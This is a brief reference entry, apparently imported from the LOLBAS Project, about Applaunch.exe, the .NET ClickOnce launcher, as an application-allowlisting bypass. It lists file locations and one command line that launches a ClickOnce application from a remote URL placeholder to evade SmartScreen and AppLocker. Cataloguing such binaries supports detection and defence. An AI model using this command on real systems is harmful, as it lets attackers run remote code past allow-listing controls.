---
title: "Applaunch.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass]
---
# Applaunch.exe

Microsoft .NET ClickOnce Launch Utility.

## How attackers use it
- **AWL Bypass** (T1127.002): Launches a ClickOnce application via `Applaunch.exe`. Bypasses SmartScreen and default AppLocker rules when the application is published as partial trust.
  `"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Applaunch.exe" /activate "{REMOTEURL}#APPLICATION_METADATA_HERE"`

## Normal locations
- `C:\Windows\Microsoft.NET\Framework\v2.0.50727\Applaunch.exe`
- `C:\Windows\Microsoft.NET\Framework64\v2.0.50727\Applaunch.exe`
- `C:\Windows\Microsoft.NET\Framework\v4.0.30319\Applaunch.exe`
- `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Applaunch.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
